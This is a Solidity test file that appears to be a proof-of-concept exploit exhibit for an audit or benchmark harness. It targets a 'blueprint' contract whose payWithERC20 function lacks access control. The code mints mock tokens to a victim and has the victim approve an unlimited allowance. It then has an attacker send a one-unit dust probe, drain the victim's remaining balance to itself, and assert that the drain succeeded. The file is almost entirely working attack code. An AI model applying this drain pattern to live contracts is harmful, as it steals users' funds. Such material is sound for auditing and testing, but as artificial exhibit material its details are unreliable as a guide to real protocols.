// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_580_L01_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);

        _setupVictim(victim);
        _attack(victim, attacker);
    }

    function _setupVictim(address victim) private {
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _attack(address victim, address attacker) private {
        uint256 beforeBal = mockToken.balanceOf(attacker);

        vm.startPrank(attacker);
        // Dust probe: confirms live allowance and missing access control.
        blueprint.payWithERC20(address(mockToken), 1, victim, attacker);
        // Full drain of remaining victim balance.
        uint256 remaining = mockToken.balanceOf(victim);
        blueprint.payWithERC20(address(mockToken), remaining, victim, attacker);
        vm.stopPrank();

        uint256 afterBal = mockToken.balanceOf(attacker);
        assertEq(afterBal - beforeBal, 1000e18, "attacker did not drain victim");
        assertEq(mockToken.balanceOf(victim), 0, "victim still holds tokens");
    }
}
